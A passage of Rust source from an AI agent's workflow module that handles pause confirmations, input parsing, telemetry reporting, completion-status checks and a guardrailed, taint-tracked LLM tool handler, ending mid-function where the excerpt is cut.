use anyhow::Result;
use tracing::warn;

use crate::config::{Config, SafetyConfig};
use crate::ui::components::{render_header, WorkshopContext};
use crate::ui::style::{Glyphs, SelfwareStyle};
use crate::workflows::{LlmCallOutput, LlmTokenUsage, VarValue, WorkflowExecutor};

use super::args::WorkflowCommands;

#[cfg_attr(not(test), allow(dead_code))]
pub(crate) const DEFAULT_WORKFLOW_NAME: &str = "default";
const MIN_WORKFLOW_AGENT_TOOL_ROUNDS: usize = 24;

pub(crate) fn resolve_workflow_tool_rounds(agent: &crate::config::AgentConfig) -> usize {
    agent.max_iterations.max(MIN_WORKFLOW_AGENT_TOOL_ROUNDS)
}

/// Asynchronously read one `[y/N]` workflow pause confirmation line from `reader`,
/// aborting immediately on the first graceful shutdown signal (Ctrl-C / SIGTERM)
/// with [`crate::workflows::WorkflowPauseCancelledError`] so the executor writes
/// a resumable `Paused` checkpoint instead of blocking on synchronous stdin.
#[cfg_attr(not(test), allow(dead_code))]
pub(crate) async fn read_workflow_pause_confirmation_async<R>(
    msg: &str,
    reader: R,
    emit_prompt: bool,
) -> Result<bool>
where
    R: tokio::io::AsyncBufRead + Unpin,
{
    use std::io::Write;
    use tokio::io::AsyncBufReadExt;

    if crate::is_shutdown_requested() {
        return Err(crate::workflows::WorkflowPauseCancelledError(msg.to_string()).into());
    }
    if emit_prompt {
        eprint!("\n   ⏸ Workflow pause: {msg}\n   Continue workflow? [y/N]: ");
        let _ = std::io::stderr().flush();
    }
    // Deliberately do NOT enter `ReplInputWaitGuard` here: `ReplInputWaitGuard`
    // marks synchronous blocking REPL line reads that cannot observe `shutdown_requested()`,
    // causing `first_signal_action(SignalTerminate, true)` to call `DrainSessionThenExit`
    // directly from the signal handler and bypass `WorkflowExecutor`'s `Paused` checkpoint.
    let mut lines = reader.lines();
    let maybe_line = tokio::select! {
        biased;
        _ = crate::shutdown_requested() => {
            if emit_prompt {
                eprintln!();
            }
            return Err(crate::workflows::WorkflowPauseCancelledError(msg.to_string()).into());
        }
        res = lines.next_line() => res?,
    };
    let ans = maybe_line.as_deref().unwrap_or("").trim();
    Ok(matches!(ans, "y" | "Y") || ans.eq_ignore_ascii_case("yes"))
}

/// Read one interactive `[y/N]` workflow pause confirmation line from OS `stdin`
/// without pinning a Tokio `spawn_blocking` thread inside `tokio::io::stdin()`
/// (which would otherwise block `tokio::runtime::Runtime::drop` until newline/EOF
/// after `SIGINT` / `SIGTERM` winds down through a `Paused` checkpoint).
async fn read_workflow_pause_stdin_confirmation(msg: &str) -> Result<bool> {
    use std::io::Write;

    if crate::is_shutdown_requested() {
        return Err(crate::workflows::WorkflowPauseCancelledError(msg.to_string()).into());
    }
    eprint!("\n   ⏸ Workflow pause: {msg}\n   Continue workflow? [y/N]: ");
    let _ = std::io::stderr().flush();

    let (tx, rx) = tokio::sync::oneshot::channel::<std::io::Result<Option<String>>>();

    #[cfg(unix)]
    struct StopFlagOnDrop(std::sync::Arc<std::sync::atomic::AtomicBool>);
    #[cfg(unix)]
    impl Drop for StopFlagOnDrop {
        fn drop(&mut self) {
            self.0.store(true, std::sync::atomic::Ordering::Release);
        }
    }

    #[cfg(unix)]
    let _stop_guard = {
        let stop = std::sync::Arc::new(std::sync::atomic::AtomicBool::new(false));
        let stop_thread = std::sync::Arc::clone(&stop);
        std::thread::Builder::new()
            .name("sw-pause-stdin".to_string())
            .spawn(move || {
                let mut buf: Vec<u8> = Vec::new();
                while !stop_thread.load(std::sync::atomic::Ordering::Acquire) {
                    let mut pfd = libc::pollfd {
                        fd: libc::STDIN_FILENO,
                        events: libc::POLLIN,
                        revents: 0,
                    };
                    let prc = unsafe { libc::poll(&mut pfd, 1, 50) };
                    if prc < 0 {
                        let err = std::io::Error::last_os_error();
                        if err.kind() == std::io::ErrorKind::Interrupted {
                            continue;
                        }
                        let _ = tx.send(Err(err));
                        return;
                    }
                    if prc == 0 {
                        continue;
                    }
                    if (pfd.revents
                        & (libc::POLLIN | libc::POLLHUP | libc::POLLERR | libc::POLLNVAL))
                        != 0
                    {
                        let mut byte = [0u8; 1];
                        let n = unsafe {
                            libc::read(
                                libc::STDIN_FILENO,
                                byte.as_mut_ptr().cast::<libc::c_void>(),
                                1,
                            )
                        };
                        if n < 0 {
                            let err = std::io::Error::last_os_error();
                            if err.kind() == std::io::ErrorKind::Interrupted {
                                continue;
                            }
                            let _ = tx.send(Err(err));
                            return;
                        }
                        if n == 0 {
                            let out = if buf.is_empty() {
                                None
                            } else {
                                Some(String::from_utf8_lossy(&buf).into_owned())
                            };
                            let _ = tx.send(Ok(out));
                            return;
                        }
                        if byte[0] == b'\n' {
                            if buf.last() == Some(&b'\r') {
                                buf.pop();
                            }
                            let _ = tx.send(Ok(Some(String::from_utf8_lossy(&buf).into_owned())));
                            return;
                        }
                        if buf.len() < 4096 {
                            buf.push(byte[0]);
                        }
                    }
                }
            })
            .map_err(|e| anyhow::anyhow!("spawn pause stdin reader thread: {e}"))?;
        StopFlagOnDrop(stop)
    };

    #[cfg(not(unix))]
    {
        std::thread::Builder::new()
            .name("sw-pause-stdin".to_string())
            .spawn(move || {
                let mut line = String::new();
                let res = match std::io::stdin().read_line(&mut line) {
                    Ok(0) => Ok(None),
                    Ok(_) => Ok(Some(line)),
                    Err(e) => Err(e),
                };
                let _ = tx.send(res);
            })
            .map_err(|e| anyhow::anyhow!("spawn pause stdin reader thread: {e}"))?;
    }

    let maybe_line = tokio::select! {
        biased;
        _ = crate::shutdown_requested() => {
            eprintln!();
            return Err(crate::workflows::WorkflowPauseCancelledError(msg.to_string()).into());
        }
        res = rx => match res {
            Ok(inner) => inner?,
            Err(_) => None,
        },
    };
    let ans = maybe_line.as_deref().unwrap_or("").trim();
    Ok(matches!(ans, "y" | "Y") || ans.eq_ignore_ascii_case("yes"))
}

/// Wire the live `StepType::Pause` handler onto a CLI `WorkflowExecutor`:
/// - In autonomous modes (`ExecutionMode::Yolo` / `ExecutionMode::Daemon`), pause
///   steps auto-confirm without blocking so extra-long unattended workflows run
///   end-to-end without human interruption.
/// - In interactive `Normal` / `AutoEdit` sessions with a live terminal on stdin,
///   prompt `[y/N]` on stderr and read one confirmation line asynchronously while
///   racing [`crate::shutdown_requested`] so the first Ctrl-C interrupts promptly.
/// - In non-interactive `Normal` / `AutoEdit` runs (`!stdin_is_tty`), leave
///   `pause_handler = None` so `StepType::Pause` fails closed honestly instead of
///   fabricating human approval.
pub(crate) fn attach_cli_workflow_pause_handler_with_tty(
    executor: WorkflowExecutor,
    exec_mode: crate::config::ExecutionMode,
    stdin_is_tty: bool,
    quiet: bool,
) -> WorkflowExecutor {
    if matches!(
        exec_mode,
        crate::config::ExecutionMode::Yolo | crate::config::ExecutionMode::Daemon
    ) {
        executor.with_pause_handler(move |msg| {
            if !quiet {
                println!(
                    "   {} Auto-confirmed workflow pause ({:?}): {}",
                    Glyphs::sprout(),
                    exec_mode,
                    msg
                );
            }
            Ok(true)
        })
    } else if stdin_is_tty {
        executor.with_async_pause_handler(|msg| async move {
            read_workflow_pause_stdin_confirmation(&msg).await
        })
    } else {
        executor
    }
}

fn attach_cli_workflow_pause_handler(
    executor: WorkflowExecutor,
    exec_mode: crate::config::ExecutionMode,
    quiet: bool,
) -> WorkflowExecutor {
    attach_cli_workflow_pause_handler_with_tty(
        executor,
        exec_mode,
        std::io::IsTerminal::is_terminal(&std::io::stdin()),
        quiet,
    )
}

fn json_value_to_var_value(value: serde_json::Value) -> VarValue {
    match value {
        serde_json::Value::Null => VarValue::Null,
        serde_json::Value::Bool(b) => VarValue::Boolean(b),
        serde_json::Value::Number(n) => VarValue::Number(n.as_f64().unwrap_or(0.0)),
        serde_json::Value::String(s) => VarValue::String(s),
        serde_json::Value::Array(arr) => {
            VarValue::List(arr.into_iter().map(json_value_to_var_value).collect())
        }
        serde_json::Value::Object(map) => VarValue::Map(
            map.into_iter()
                .map(|(k, v)| (k, json_value_to_var_value(v)))
                .collect(),
        ),
    }
}

/// Workflow file kind for determining how to handle workflow files
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub(crate) enum WorkflowFileKind {
    Swl,
    Yaml,
}

/// Determine the workflow file kind from a path
pub(crate) fn workflow_file_kind(path: &std::path::Path) -> Option<WorkflowFileKind> {
    match path.extension().and_then(|ext| ext.to_str()) {
        Some("swl") => Some(WorkflowFileKind::Swl),
        Some("yaml") | Some("yml") => Some(WorkflowFileKind::Yaml),
        _ => None,
    }
}

/// Parse workflow input variables in KEY=VALUE format, preserving typed JSON
/// booleans, numbers, arrays, objects, and null when valid JSON.
pub(crate) fn parse_workflow_inputs(
    values: &[String],
) -> Result<std::collections::HashMap<String, VarValue>> {
    let mut inputs = std::collections::HashMap::new();
    for kv in values {
        if let Some((k, v)) = kv.split_once('=') {
            let parsed = match serde_json::from_str::<serde_json::Value>(v) {
                Ok(json_val) => json_value_to_var_value(json_val),
                Err(_) => VarValue::String(v.to_string()),
            };
            inputs.insert(k.to_string(), parsed);
        } else {
            anyhow::bail!("Invalid input format '{}', expected KEY=VALUE", kv);
        }
    }
    Ok(inputs)
}

pub(crate) fn workflow_llm_output_from_response(
    response: crate::api::ChatResponse,
) -> Result<LlmCallOutput> {
    let usage = LlmTokenUsage {
        prompt_tokens: response.usage.prompt_tokens as u64,
        completion_tokens: response.usage.completion_tokens as u64,
        total_tokens: response.usage.total_tokens as u64,
    };
    // Provider-reported only; `None` stays uncosted (never priced from
    // token counts).
    let reported_cost_usd = response.usage.cost;
    let model = response.model.clone();

    let choice = response
        .choices
        .into_iter()
        .next()
        .ok_or_else(|| anyhow::anyhow!("model returned no choices"))?;
    let text = choice.message.content.text_all();
    let content = if !text.trim().is_empty() {
        text
    } else if let Some(reasoning) = choice
        .reasoning_content
        .filter(|s| !s.trim().is_empty())
        .or_else(|| {
            choice
                .message
                .reasoning_content
                .filter(|s| !s.trim().is_empty())
        })
    {
        reasoning
    } else {
        anyhow::bail!("model returned empty content");
    };

    let valid_reported_cost = reported_cost_usd.filter(|c| c.is_finite() && *c >= 0.0);
    let mut out = LlmCallOutput::text(content)
        .with_model(model)
        .with_reported_cost(valid_reported_cost)
        .with_uncosted_rounds(valid_reported_cost.is_none());
    if usage.known_tokens() > 0 {
        out = out
            .with_usage(usage)
            .with_unmetered_rounds(!usage.is_complete_for_budget());
    }
    Ok(out)
}

pub(crate) fn workflow_llm_output_from_response_with_meta(
    response: crate::api::ChatResponse,
    meta: &crate::api::types::ChatMetadata,
) -> Result<LlmCallOutput> {
    let provider_complete = meta.is_w5_cap_complete_metadata(&response.usage);
    let out = workflow_llm_output_from_response(response)?;
    let unmetered = out.has_unmetered_rounds || !provider_complete;
    Ok(out.with_unmetered_rounds(unmetered))
}

pub(crate) fn workflow_completion_caveats(
    result: &crate::workflows::WorkflowResult,
) -> (Vec<String>, bool) {
    let unmetered = result.telemetry.effective_unmetered_llm_calls();
    let mut iter_step_prefixes = std::collections::HashSet::new();
    let mut skipped_loop_iterations: u64 = 0;
    let mut failed_loop_iterations: u64 = 0;
    for (id, r) in &result.step_results {
        if let Some((base, suffix)) = id.rsplit_once('@') {
            if !base.is_empty() && !suffix.is_empty() && suffix.chars().all(|c| c.is_ascii_digit())
            {
                iter_step_prefixes.insert(base);
            }
        }
        if id.contains('@') {
            match r.status {
                crate::workflows::StepStatus::Skipped => skipped_loop_iterations += 1,
                crate::workflows::StepStatus::Failed => failed_loop_iterations += 1,
                _ => {}
            }
        }
    }

    let mut loop_derived_non_iter_skips: u64 = 0;
    let mut distinct_non_iter_skips: u64 = 0;
    let mut distinct_non_iter_failures: u64 = 0;
    for (id, r) in &result.step_results {
        if !id.contains('@') && r.status == crate::workflows::StepStatus::Skipped {
            let is_loop_body_aggregate = iter_step_prefixes.contains(id.as_str());
            let is_loop_container_partial_skip = skipped_loop_iterations > 0
                && r.error
                    .as_deref()
                    .is_some_and(|e| e.starts_with("loop skipped "));
            if is_loop_body_aggregate || is_loop_container_partial_skip {
                loop_derived_non_iter_skips += 1;
            } else {
                distinct_non_iter_skips += 1;
            }
        } else if !id.contains('@')
            && r.status == crate::workflows::StepStatus::Failed
            && !iter_step_prefixes.contains(id.as_str())
        {
            distinct_non_iter_failures += 1;
        }
    }

    let telemetry_distinct_skips = result
        .telemetry
        .skipped_steps
        .saturating_sub(skipped_loop_iterations)
        .saturating_sub(loop_derived_non_iter_skips);
    let skipped_steps = distinct_non_iter_skips.max(telemetry_distinct_skips);
    let failed_steps = if result.failed_steps().is_empty() {
        0
    } else {
        (failed_loop_iterations + distinct_non_iter_failures).max(1)
    };

    let mut caveats = Vec::new();
    if failed_steps > 0 {
        caveats.push(format!("{} step(s) failed", failed_steps));
    }
    if skipped_loop_iterations > 0 {
        caveats.push(format!(
            "{} loop iteration(s) skipped",
            skipped_loop_iterations
        ));
    }
    if skipped_steps > 0 {
        caveats.push(format!("{} step(s) skipped", skipped_steps));
    }
    let has_skips = skipped_loop_iterations > 0 || skipped_steps > 0;
    if unmetered > 0 {
        caveats.push(format!(
            "token accounting unverified on {} LLM call(s)",
            unmetered
        ));
    }
    (caveats, has_skips)
}

pub(crate) fn workflow_completion_line(result: &crate::workflows::WorkflowResult) -> String {
    let (caveats, has_skips) = workflow_completion_caveats(result);
    let has_failed_steps = !result.failed_steps().is_empty();
    let zero_completed_live =
        result.status.is_terminal_ok() && result.has_zero_completed_live_steps();

    if has_failed_steps
        || zero_completed_live
        || result.status == crate::workflows::WorkflowStatus::Failed
        || result.stop_reason.is_some()
    {
        let mut details = Vec::new();
        if zero_completed_live {
            details.push("0 steps completed".to_string());
        }
        details.extend(caveats);
        if let Some(reason) = &result.stop_reason {
            details.push(format!("stopped: {reason}"));
        }
        let detail = if details.is_empty() {
            "execution failed".to_string()
        } else {
            details.join("; ")
        };
        format!("Workflow failed in {}ms ({})", result.duration_ms, detail)
    } else if result.status == crate::workflows::WorkflowStatus::DryRun {
        if caveats.is_empty() {
            format!(
                "Workflow dry-run preview (no steps or guardrails executed) in {}ms",
                result.duration_ms
            )
        } else {
            format!(
                "Workflow dry-run preview (no steps or guardrails executed) in {}ms ({})",
                result.duration_ms,
                caveats.join("; ")
            )
        }
    } else if result.status == crate::workflows::WorkflowStatus::CompletedWithSkips || has_skips {
        let detail = if caveats.is_empty() {
            "steps skipped".to_string()
        } else {
            caveats.join("; ")
        };
        format!("Workflow partial in {}ms ({})", result.duration_ms, detail)
    } else if caveats.is_empty() {
        format!(
            "Workflow completed successfully in {}ms",
            result.duration_ms
        )
    } else {
        format!(
            "Workflow completed in {}ms (steps finished; {})",
            result.duration_ms,
            caveats.join("; ")
        )
    }
}

pub(crate) fn verify_workflow_dry_run_completion(
    kind_label: &str,
    workflow_name: &str,
    result: &crate::workflows::WorkflowResult,
) -> Result<String> {
    if result.status == crate::orchestration::workflows::WorkflowStatus::Failed
        || !result.failed_steps().is_empty()
        || result.stop_reason.is_some()
    {
        let mut failed: Vec<String> = result
            .step_results
            .iter()
            .filter(|(_, s)| s.status == crate::orchestration::workflows::StepStatus::Failed)
            .map(|(name, s)| format!("{}: {}", name, s.error.as_deref().unwrap_or("step failed")))
            .collect();
        failed.sort();
        if result.status.is_terminal_ok() && result.has_zero_completed_live_steps() {
            failed.push("0 steps completed (all recorded steps were skipped)".to_string());
        }
        if let Some(reason) = &result.stop_reason {
            failed.push(format!("stopped: {reason}"));
        }
        anyhow::bail!(
            "{} workflow '{}' failed (dry-run) after {}ms ({})",
            kind_label,
            workflow_name,
            result.duration_ms,
            if failed.is_empty() {
                "no step details".to_string()
            } else {
                failed.join("; ")
            }
        );
    }

    let (caveats, _) = workflow_completion_caveats(result);
    let completion_line = workflow_completion_line(result);

    if result.status == crate::orchestration::workflows::WorkflowStatus::DryRun {
        return Ok(completion_line);
    }

    if result.status == crate::orchestration::workflows::WorkflowStatus::Completed {
        anyhow::bail!(
            "{} workflow '{}' dry-run must not report Completed without executing steps or guardrails: {}",
            kind_label,
            workflow_name,
            completion_line
        );
    }

    if result.status == crate::orchestration::workflows::WorkflowStatus::CompletedWithSkips {
        anyhow::bail!(
            "{} workflow '{}' did not complete cleanly (dry-run): {}",
            kind_label,
            workflow_name,
            completion_line
        );
    }

    anyhow::bail!(
        "{} workflow '{}' ended with status {:?} (dry-run) after {}ms{}",
        kind_label,
        workflow_name,
        result.status,
        result.duration_ms,
        if caveats.is_empty() {
            String::new()
        } else {
            format!(" ({})", caveats.join("; "))
        }
    )
}

pub(crate) fn verify_swl_dry_run_completion(
    workflow_name: &str,
    result: &crate::workflows::WorkflowResult,
) -> Result<String> {
    verify_workflow_dry_run_completion("SWL", workflow_name, result)
}

pub(crate) fn verify_live_workflow_completion(
    workflow_name: &str,
    result: &crate::workflows::WorkflowResult,
) -> Result<()> {
    if !result.is_terminal_ok_for_mode(false) {
        let mut failed: Vec<String> = result
            .step_results
            .iter()
            .filter(|(_, s)| s.status == crate::orchestration::workflows::StepStatus::Failed)
            .map(|(name, s)| format!("{}: {}", name, s.error.as_deref().unwrap_or("step failed")))
            .collect();
        failed.sort();
        if result.status.is_terminal_ok() && result.has_zero_completed_live_steps() {
            failed.push("0 steps completed (all recorded steps were skipped)".to_string());
        }
        if let Some(reason) = &result.stop_reason {
            failed.push(format!("stopped: {reason}"));
        }
        if !failed.is_empty() {
            anyhow::bail!(
                "workflow '{}' failed after {}ms ({})",
                workflow_name,
                result.duration_ms,
                failed.join("; ")
            );
        }
        if matches!(
            result.status,
            crate::workflows::WorkflowStatus::Paused | crate::workflows::WorkflowStatus::Cancelled
        ) && matches!(
            crate::shutdown_reason(),
            Some(crate::ShutdownReason::UserInterrupt | crate::ShutdownReason::SignalTerminate)
        ) {
            return Err(
                anyhow::Error::new(crate::errors::AgentError::Cancelled).context(format!(
                    "workflow '{}' ended with status {:?} after {}ms",
                    workflow_name, result.status, result.duration_ms
                )),
            );
        }
        anyhow::bail!(
            "workflow '{}' ended with status {:?} after {}ms",
            workflow_name,
            result.status,
            result.duration_ms
        );
    }
    Ok(())
}

pub(crate) fn workflow_tokens_line(telemetry: &crate::workflows::WorkflowTelemetry) -> String {
    let total = telemetry.measured_tokens();
    let unmetered = telemetry.effective_unmetered_llm_calls();
    if unmetered == 0 {
        format!(
            "Tokens: {} in / {} out / {} total",
            telemetry.prompt_tokens, telemetry.completion_tokens, total
        )
    } else if total == 0 {
        format!(
            "Tokens: not tracked ({} LLM call(s) reported no token usage)",
            unmetered
        )
    } else {
        format!(
            "Tokens: {} in / {} out / {} known total (incomplete; {} LLM call(s) had missing or incomplete provider token usage)",
            telemetry.prompt_tokens,
            telemetry.completion_tokens,
            total,
            unmetered
        )
    }
}

pub(crate) fn print_workflow_telemetry(result: &crate::workflows::WorkflowResult) {
    if result.telemetry.llm_calls == 0 {
        return;
    }

    println!("\n   {} Telemetry:", Glyphs::journal());
    println!(
        "      LLM calls: {}",
        result.telemetry.llm_calls.to_string().garden_healthy()
    );
    println!("      {}", workflow_tokens_line(&result.telemetry));
    println!("      {}", workflow_cost_line(&result.telemetry));
    println!("      LLM latency: {}ms", result.telemetry.llm_latency_ms);
}

/// Print the id of a checkpointed workflow run before it starts.
pub(crate) fn print_workflow_run_id(run: &crate::workflows::WorkflowRun) {
    let verb = if run.resume_from.is_some() {
        "Resuming run"
    } else {
        "Run id"
    };
    println!(
        "   {} {}: {}",
        Glyphs::journal(),
        verb,
        run.run_id.as_str().emphasis()
    );
}

/// After a failed run, name the command that resumes it — only when the
/// checkpoint actually exists (never promise a resume that cannot work).
pub(crate) fn print_workflow_resume_hint(result: &crate::workflows::WorkflowResult, file: &str) {
    let Some(run_id) = result.run_id.as_deref() else {
        return;
    };
    let Ok(cwd) = std::env::current_dir() else {
        return;
    };
    let store = crate::workflows::CheckpointStore::for_workspace(&cwd);
    if store.path_for(run_id).is_ok_and(|path| path.is_file()) {
        println!(
            "   {} Resume with: selfware workflow run {} --resume {}",
            Glyphs::compass(),
            file,
            run_id
        );
    }
}

/// The workflow telemetry cost line: a dollar figure only when the provider
/// reported one ("Cost: cost $0.0123", "Cost: known cost $… (incomplete …)",
/// "Cost: cost not tracked …").
pub(crate) fn workflow_cost_line(telemetry: &crate::workflows::WorkflowTelemetry) -> String {
    let phrase = telemetry.cost_phrase();
    let mut chars = phrase.chars();
    match chars.next() {
        Some(first) => format!("{}{}", first.to_uppercase(), chars.as_str()),
        None => phrase,
    }
}

pub(crate) fn workflow_agent_label(prompt: &str) -> String {
    prompt
        .lines()
        .next()
        .and_then(|line| line.strip_prefix("SWL agent: "))
        .map(str::trim)
        .filter(|label| !label.is_empty())
        .unwrap_or("workflow_llm")
        .to_string()
}

/// Parse the comma-separated `Requested tools: ...` line emitted by SWL agent lowering.
pub(crate) fn workflow_requested_tools(prompt: &str) -> Vec<String> {
    prompt
        .lines()
        .find_map(|line| line.strip_prefix("Requested tools:"))
        .map(|list| {
            list.split(',')
                .map(str::trim)
                .filter(|name| !name.is_empty())
                .map(str::to_string)
                .collect()
        })
        .unwrap_or_default()
}

#[cfg(test)]
pub(crate) fn build_workflow_llm_handler_with_safety(
    client: std::sync::Arc<crate::api::ApiClient>,
    model_label: String,
    safety_config: &SafetyConfig,
) -> crate::workflows::LlmHandler {
    build_workflow_llm_handler_with_guardrails(
        client,
        model_label,
        safety_config,
        Vec::new(),
        std::collections::HashMap::new(),
    )
}

fn var_value_to_guard_json(value: &VarValue) -> serde_json::Value {
    match value {
        VarValue::String(s) => serde_json::Value::String(s.clone()),
        VarValue::Number(n) => {
            serde_json::Value::Number(serde_json::Number::from_f64(*n).unwrap_or_else(|| 0.into()))
        }
        VarValue::Boolean(b) => serde_json::Value::Bool(*b),
        VarValue::List(items) => {
            serde_json::Value::Array(items.iter().map(var_value_to_guard_json).collect())
        }
        VarValue::Map(m) => serde_json::Value::Object(
            m.iter()
                .map(|(k, v)| (k.clone(), var_value_to_guard_json(v)))
                .collect(),
        ),
        VarValue::Null => serde_json::Value::Null,
    }
}

fn compile_step_tool_guards(
    enforcer: &crate::swl::guardrails::GuardrailEnforcer,
    step_guards: std::collections::HashMap<String, Vec<crate::swl::parser::ast::Guardrail>>,
) -> std::collections::HashMap<String, Vec<crate::swl::guardrails::GuardrailDef>> {
    use crate::swl::guardrails::{Condition, GuardrailDef, GuardrailType, ViolationAction};

    step_guards
        .into_iter()
        .map(|(step_id, guards)| {
            let defs = guards
                .into_iter()
                .map(|g| {
                    let fallback = g
                        .name
                        .clone()
                        .unwrap_or_else(|| "step_tool_guard".to_string());
                    enforcer
                        .build_step_guardrail_def(&g, GuardrailType::PreTool, &fallback)
                        .unwrap_or_else(|_| GuardrailDef {
                            name: fallback,
                            guardrail_type: GuardrailType::PreTool,
                            condition: Condition::Inline("false".to_string()),
                            on_violation: ViolationAction::Block,
                            description: Some("Invalid step tool guardrail (fail closed)".into()),
                            severity: None,
                            tags: Vec::new(),
                        })
                })
                .collect();
            (step_id, defs)
        })
        .collect()
}

fn build_tool_guardrail_context(
    runtime_ctx: Option<&crate::orchestration::workflows::WorkflowStepRuntimeContext>,
    agent_label: &str,
    tool_name: &str,
    tool_input: &str,
) -> crate::swl::guardrails::GuardrailContext {
    let mut ctx = crate::swl::guardrails::GuardrailContext::new()
        .with_current_agent(agent_label)
        .with_current_tool(tool_name)
        .with_tool_input(tool_input);

    if let Some(rt) = runtime_ctx {
        if let Some(wf_name) = &rt.workflow_name {
            ctx.state
                .insert("workflow_name".to_string(), serde_json::json!(wf_name));
        }
        for (key, value) in &rt.variables {
            let json_val = var_value_to_guard_json(value);
            if let Some(s) = value.as_string() {
                ctx.agent_outputs.insert(key.clone(), s);
            }
            ctx.state.insert(key.clone(), json_val.clone());
            ctx.workflow_inputs.insert(key.clone(), json_val);
        }
    }

    ctx
}

fn format_guardrail_block_reason(summary: &crate::swl::guardrails::GuardrailSummary) -> String {
    let details: Vec<String> = summary
        .outcomes
        .iter()
        .filter_map(|o| match &o.result {
            crate::swl::guardrails::EvaluationResult::Fail { reason } => {
                Some(format!("{}: {}", o.guardrail_name, reason))
            }
            crate::swl::guardrails::EvaluationResult::Error { message } => {
                Some(format!("{}: {}", o.guardrail_name, message))
            }
            crate::swl::guardrails::EvaluationResult::Pass => None,
        })
        .collect();
    if details.is_empty() {
        format!("{} violation(s)", summary.failed + summary.errors)
    } else {
        details.join("; ")
    }
}

#[derive(Clone)]
pub(crate) struct WorkflowToolPolicyState {
    pub(crate) session_taint:
        std::sync::Arc<std::sync::RwLock<crate::safety::taint_airlock::SessionTaintState>>,
    pub(crate) run_supervisor: std::sync::Arc<crate::supervision::RunSupervisor>,
    pub(crate) yolo_manager: std::sync::Arc<crate::safety::yolo::YoloManager>,
    pub(crate) permission_store:
        std::sync::Arc<std::sync::RwLock<crate::safety::permissions::PermissionStore>>,
    pub(crate) approval_callback: Option<crate::swl::runtime::SwlToolApprovalCallback>,
    pub(crate) touched_test_artifacts:
        std::sync::Arc<std::sync::Mutex<std::collections::BTreeSet<String>>>,
}

impl WorkflowToolPolicyState {
    pub(crate) fn from_config(config: &Config) -> Self {
        let initial_taint = crate::supervision::run_supervisor::current_inherited_subagent_taint()
            .unwrap_or_default();
        Self {
            session_taint: std::sync::Arc::new(std::sync::RwLock::new(initial_taint)),
            run_supervisor: std::sync::Arc::new(crate::supervision::RunSupervisor::new()),
            yolo_manager: std::sync::Arc::new(
                crate::safety::taint_airlock::build_yolo_manager_from_config(config),
            ),
            permission_store: std::sync::Arc::new(std::sync::RwLock::new(
                crate::safety::permissions::PermissionStore::new(),
            )),
            approval_callback: None,
            touched_test_artifacts: std::sync::Arc::new(std::sync::Mutex::new(
                std::collections::BTreeSet::new(),
            )),
        }
    }

    pub(crate) fn merge_checkpoint_taint(
        &self,
        taint: &crate::safety::taint_airlock::SessionTaintState,
    ) {
        let mut guard = self
            .session_taint
            .write()
            .unwrap_or_else(|e| e.into_inner());
        guard.merge(taint);
        if guard.is_tainted() {
            crate::supervision::run_supervisor::record_current_subagent_taint(&guard);
        }
    }
}

fn build_workflow_tool_registry(
    config: &Config,
    safety_config: &SafetyConfig,
    policy: &WorkflowToolPolicyState,
) -> crate::tools::ToolRegistry {
    let mut subagent_cfg = config.clone();
    subagent_cfg.safety = safety_config.clone();
    let (depth, max_depth) =
        match crate::supervision::run_supervisor::current_inherited_subagent_depth() {
            Some((cur, inherited_max)) => (
                cur,
                inherited_max.min(subagent_cfg.agent.max_subagent_depth),
            ),
            None => (0, subagent_cfg.agent.max_subagent_depth),
        };
    let mut registry =
        crate::tools::ToolRegistry::with_configs(Some(safety_config), Some(&subagent_cfg.computer));
    registry.configure_subagent_tool_with_taint(
        std::sync::Arc::clone(&policy.run_supervisor),
        subagent_cfg,
        depth,
        max_depth,
        None,
        Some(std::sync::Arc::clone(&policy.session_taint)),
    );
    registry
}

#[cfg(test)]
pub(crate) fn build_workflow_llm_handler_with_guardrails(
    client: std::sync::Arc<crate::api::ApiClient>,
    model_label: String,
    safety_config: &SafetyConfig,
    tool_guardrails: Vec<crate::swl::parser::ast::Guardrail>,
    step_tool_guardrails: std::collections::HashMap<
        String,
        Vec<crate::swl::parser::ast::Guardrail>,
    >,
) -> crate::workflows::LlmHandler {
    let policy = WorkflowToolPolicyState::from_config(client.config());
    build_workflow_llm_handler_with_policy(
        client,
        model_label,
        safety_config,
        tool_guardrails,
        step_tool_guardrails,
        policy,
    )
}

pub(crate) fn build_workflow_llm_handler_with_policy(
    client: std::sync::Arc<crate::api::ApiClient>,
    model_label: String,
    safety_config: &SafetyConfig,
    tool_guardrails: Vec<crate::swl::parser::ast::Guardrail>,
    step_tool_guardrails: std::collections::HashMap<
        String,
        Vec<crate::swl::parser::ast::Guardrail>,
    >,
    policy: WorkflowToolPolicyState,
) -> crate::workflows::LlmHandler {
    use crate::api::types::{FunctionDefinition, Message, ToolCall, ToolDefinition, ToolFunction};
    use crate::safety::checker::SafetyChecker;
    use crate::swl::guardrails::{GuardrailEnforcer, GuardrailType, ViolationAction};
    use std::sync::Arc;

    let registry = Arc::new(build_workflow_tool_registry(
        client.config(),
        safety_config,
        &policy,
    ));
    let checker = Arc::new(SafetyChecker::new(safety_config));
    let mut enforcer = GuardrailEnforcer::new();
    if !tool_guardrails.is_empty() {
        enforcer.register_guardrails(&tool_guardrails);
    }
    let compiled_step_guards = Arc::new(compile_step_tool_guards(&enforcer, step_tool_guardrails));
    let enforcer = Arc::new(enforcer);

    Box::new(move |prompt, ctx| {
        let client = Arc::clone(&client);
        let registry = Arc::clone(&registry);
        let checker = Arc::clone(&checker);
        let enforcer = Arc::clone(&enforcer);
        let compiled_step_guards = Arc::clone(&compiled_step_guards);
        let policy = policy.clone();
        let model_label = model_label.clone();
        let agent_label = workflow_agent_label(prompt);
        let runtime_ctx = crate::orchestration::workflows::CURRENT_WORKFLOW_STEP
            .try_with(|c| c.clone())
            .ok();
        let mut requested_tools = workflow_requested_tools(prompt);
        if let Some(rt) = &runtime_ctx {
            for tool in &rt.tools {
                if !requested_tools.iter().any(|existing| existing == tool) {
                    requested_tools.push(tool.clone());
                }
            }
        }
        let step_guards: Vec<crate::swl::guardrails::GuardrailDef> = runtime_ctx
            .as_ref()
            .and_then(|rt| compiled_step_guards.get(&rt.step_id))
            .cloned()
            .unwrap_or_default();
        let request = if ctx.is_empty() {
            prompt.to_string()
        } else {
            format!("{prompt}\n\nContext:\n{}", ctx.join("\n"))
        };

        // Native async — no block_in_place/block_on bridge, so the workflow
        // step's select! timeout can preempt (and drop) the in-flight request.
        Box::pin(async move {
            let step_client = match runtime_ctx.as_ref() {
                Some(rt) => crate::swl::runtime::resolve_step_client(
                    &client,
                    rt.model.as_deref(),
                    rt.max_tokens,
                    rt.temperature,
                )?,
                None => Arc::clone(&client),
            };
